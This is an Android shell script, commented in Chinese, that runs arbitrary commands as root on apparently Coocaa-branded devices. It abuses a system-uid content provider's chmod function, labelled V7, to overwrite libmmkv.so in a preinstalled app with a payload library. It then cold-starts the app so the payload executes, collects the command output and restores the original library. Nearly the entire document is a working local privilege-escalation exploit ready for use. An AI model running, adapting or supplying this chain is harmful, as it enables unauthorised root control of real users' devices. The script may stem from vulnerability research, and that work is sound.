#!/system/bin/sh
# rootrun.sh —— 以 root 身份执行一条命令（本机跑通的最小实现）
#
# 在设备上跑（由 adb shell / 普通 shell 触发，不需要先有 root）：
#   sh /data/local/tmp/rootrun.sh "id; mount | grep ' / '"
#
# 依赖：
#   /data/local/tmp/libpayload.so   ← payload.c 编译产物
#   已安装 com.dsh.sysprobe          ← V7（provider chmod）的调用方
#
# 流程：V7 chmod → 覆盖预装应用的库 → 冷启动 → payload 连 cmdexecutor → 收输出 → 还原库

CMD="$1"
[ -z "$CMD" ] && { echo "usage: rootrun.sh \"cmd\""; exit 1; }

# 选一个「预装 + uid 1000 + 启动必然加载 libmmkv.so」的应用；换固件要重新确认
PKG=com.coocaa.aigc.home
ACT=$PKG/.home.rootpage.HomeActivity
D=$(ls -d /data/app/$PKG-*/lib/arm 2>/dev/null | head -1)
[ -z "$D" ] && { echo "lib dir not found: $PKG"; exit 1; }

# V7：让 provider（uid 1000）去 chmod，参数是 "MODE PATH"
chmod_p() {
  am force-stop com.dsh.sysprobe
  am start -n com.dsh.sysprobe/.MainActivity --ei cmdIndex 0 --es cmdParam "$1" >/dev/null 2>&1
  sleep 1
}

# 厂商守护进程会把 /data/ccos 重置成 0700，每次都要重新放开
chmod_p "0777 /data/ccos"

# 原始库只备份一次（后面要靠它还原）
if [ ! -f /data/ccos/bak_libmmkv.so ]; then
  cat $D/libmmkv.so > /data/ccos/bak_libmmkv.so
fi

# 写命令 + 清旧输出
printf '%s' "$CMD" > /data/ccos/rcmd
chmod 0666 /data/ccos/rcmd
rm -f /data/ccos/rout

# 放开目标库（文件属主是 system，正好归 provider 管）
chmod_p "0777 $D/libmmkv.so"
cat /data/local/tmp/libpayload.so > $D/libmmkv.so

# 冷启动，让 constructor 在 uid 1000 进程里跑
am force-stop $PKG
sleep 1
am start -n $ACT >/dev/null 2>&1
sleep 8

echo "=== root output ==="
cat /data/ccos/rout 2>&1
echo

# 还原原库并重启桌面，避免应用长期跑在假库上
cp /data/ccos/bak_libmmkv.so $D/libmmkv.so
am force-stop $PKG
sleep 1
am start -n $ACT >/dev/null 2>&1
